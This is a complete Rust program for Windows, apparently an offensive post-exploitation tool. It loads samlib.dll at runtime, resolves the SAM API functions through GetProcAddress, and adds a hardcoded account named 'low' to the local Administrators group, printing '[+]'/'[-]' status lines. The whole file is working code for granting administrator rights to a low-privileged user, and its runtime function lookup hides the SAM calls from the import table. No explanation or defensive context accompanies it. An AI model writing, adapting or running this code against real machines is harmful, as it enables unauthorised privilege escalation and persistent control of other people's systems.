use std::ffi::OsStr;
use std::iter::once;
use std::os::windows::ffi::OsStrExt;
use std::ptr;

use windows_sys::Win32::Foundation::{GetLastError, FALSE, NTSTATUS, STATUS_SUCCESS, FreeLibrary};
use windows_sys::Win32::Security::{LookupAccountNameW, SidTypeUnknown, PSID};
use windows_sys::Win32::System::LibraryLoader::{GetProcAddress, LoadLibraryW};

const MAXIMUM_ALLOWED: u32 = 0x02000000;
const ALIAS_RID_ADMINS: u32 = 544;

type SamHandle             = *mut std::ffi::c_void;
type FnSamConnect          = unsafe extern "system" fn(*const std::ffi::c_void, *mut SamHandle, u32, *const ObjectAttributes) -> NTSTATUS;
type FnSamOpenDomain       = unsafe extern "system" fn(SamHandle, u32, PSID, *mut SamHandle) -> NTSTATUS;
type FnSamOpenAlias        = unsafe extern "system" fn(SamHandle, u32, u32, *mut SamHandle) -> NTSTATUS;
type FnSamAddMemberToAlias = unsafe extern "system" fn(SamHandle, PSID) -> NTSTATUS;
type FnSamCloseHandle      = unsafe extern "system" fn(SamHandle) -> NTSTATUS;

#[repr(C)]
struct ObjectAttributes {
    length:                      u32,
    root_directory:              *mut std::ffi::c_void,
    object_name:                 *mut std::ffi::c_void,
    attributes:                  u32,
    security_descriptor:         *mut std::ffi::c_void,
    security_quality_of_service: *mut std::ffi::c_void,
}

impl ObjectAttributes {
    fn empty() -> Self {
        Self {
            length: std::mem::size_of::<Self>() as u32,
            root_directory: ptr::null_mut(),
            object_name: ptr::null_mut(),
            attributes: 0,
            security_descriptor: ptr::null_mut(),
            security_quality_of_service: ptr::null_mut(),
        }
    }
}

// S-1-5-32  (NT Authority \ BUILTIN)
fn builtin_sid() -> [u8; 12] {
    [0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x05, 0x20, 0x00, 0x00, 0x00]
}

fn to_wide(s: &str) -> Vec<u16> {
    OsStr::new(s).encode_wide().chain(once(0)).collect()
}

fn main() {
    let username = "low";

    match add_via_sam(username) {
        Ok(())   => println!("[+] '{}' added to Administrators via SAM API.", username),
        Err(nt)  => eprintln!("[-] NTSTATUS: 0x{:08X}", nt),
    }
}

fn add_via_sam(username: &str) -> Result<(), u32> {
    let hlib = unsafe { LoadLibraryW(to_wide("samlib.dll").as_ptr()) };
    if hlib.is_null() { return Err(unsafe { GetLastError() }); }

    macro_rules! load {
        ($sym:literal, $ty:ty) => {
            match unsafe { GetProcAddress(hlib, concat!($sym, "\0").as_bytes().as_ptr()) } {
                Some(f) => unsafe { std::mem::transmute::<_, $ty>(f) },
                None    => { unsafe { FreeLibrary(hlib) }; return Err(unsafe { GetLastError() }); }
            }
        };
    }

    let sam_connect : FnSamConnect          = load!("SamConnect",          FnSamConnect);
    let sam_open_dom: FnSamOpenDomain       = load!("SamOpenDomain",       FnSamOpenDomain);
    let sam_open_al : FnSamOpenAlias        = load!("SamOpenAlias",        FnSamOpenAlias);
    let sam_add     : FnSamAddMemberToAlias = load!("SamAddMemberToAlias", FnSamAddMemberToAlias);
    let sam_close   : FnSamCloseHandle      = load!("SamCloseHandle",      FnSamCloseHandle);

    let user_sid = lookup_sid(username)?;

    let attrs = ObjectAttributes::empty();
    let mut h_sam: SamHandle = ptr::null_mut();
    let nt = unsafe { sam_connect(ptr::null(), &mut h_sam, MAXIMUM_ALLOWED, &attrs) };
    if nt != STATUS_SUCCESS { unsafe { FreeLibrary(hlib) }; return Err(nt as u32); }

    let builtin = builtin_sid();
    let mut h_domain: SamHandle = ptr::null_mut();
    let nt = unsafe { sam_open_dom(h_sam, MAXIMUM_ALLOWED, builtin.as_ptr() as PSID, &mut h_domain) };
    if nt != STATUS_SUCCESS { unsafe { sam_close(h_sam); FreeLibrary(hlib) }; return Err(nt as u32); }

    let mut h_alias: SamHandle = ptr::null_mut();
    let nt = unsafe { sam_open_al(h_domain, MAXIMUM_ALLOWED, ALIAS_RID_ADMINS, &mut h_alias) };
    if nt != STATUS_SUCCESS { unsafe { sam_close(h_domain); sam_close(h_sam); FreeLibrary(hlib) }; return Err(nt as u32); }

    let nt = unsafe { sam_add(h_alias, user_sid.as_ptr() as PSID) };

    unsafe { sam_close(h_alias); sam_close(h_domain); sam_close(h_sam); FreeLibrary(hlib) };

    if nt == STATUS_SUCCESS { Ok(()) } else { Err(nt as u32) }
}

fn lookup_sid(username: &str) -> Result<Vec<u8>, u32> {
    let user_wide = to_wide(username);
    let (mut sid_sz, mut dom_sz) = (0u32, 0u32);
    let mut sid_type = SidTypeUnknown;

    unsafe {
        LookupAccountNameW(ptr::null(), user_wide.as_ptr(),
            ptr::null_mut(), &mut sid_sz, ptr::null_mut(), &mut dom_sz, &mut sid_type)
    };
    if sid_sz == 0 { return Err(unsafe { GetLastError() }); }

    let mut sid_buf = vec![0u8; sid_sz as usize];
    let mut dom_buf = vec![0u16; dom_sz as usize];

    let ok = unsafe {
        LookupAccountNameW(ptr::null(), user_wide.as_ptr(),
            sid_buf.as_mut_ptr() as PSID, &mut sid_sz,
            dom_buf.as_mut_ptr(), &mut dom_sz, &mut sid_type)
    };

    if ok == FALSE { Err(unsafe { GetLastError() }) } else { Ok(sid_buf) }
}